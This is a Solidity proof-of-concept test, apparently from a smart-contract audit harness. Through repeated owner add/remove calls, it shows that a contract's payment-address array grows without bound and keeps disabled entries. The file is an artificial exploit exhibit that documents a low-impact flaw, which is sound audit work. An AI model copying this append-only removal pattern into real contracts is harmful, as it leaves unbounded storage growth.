// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);

        uint256 beforeLen = blueprint.getPaymentAddresses().length;

        // Owner churn: add then remove distinct addresses. Removal only flips
        // paymentAddressEnableMp and never shrinks the append-only array.
        for (uint256 i = 0; i < 5; i++) {
            address p = address(uint160(0x1000 + i));
            blueprint.addPaymentAddress(p);
            blueprint.removePaymentAddress(p);
        }

        uint256 afterLen = blueprint.getPaymentAddresses().length;
        assertEq(afterLen, beforeLen + 5, "array did not grow monotonically on add/remove churn");

        address[] memory list = blueprint.getPaymentAddresses();
        // The removed address is still retained in the enumeration array...
        assertEq(list[beforeLen], address(uint160(0x1000)), "removed address not retained");
        // ...even though it is disabled.
        assertFalse(
            blueprint.paymentAddressEnableMp(address(uint160(0x1000))),
            "removed address should be disabled"
        );
    }
}
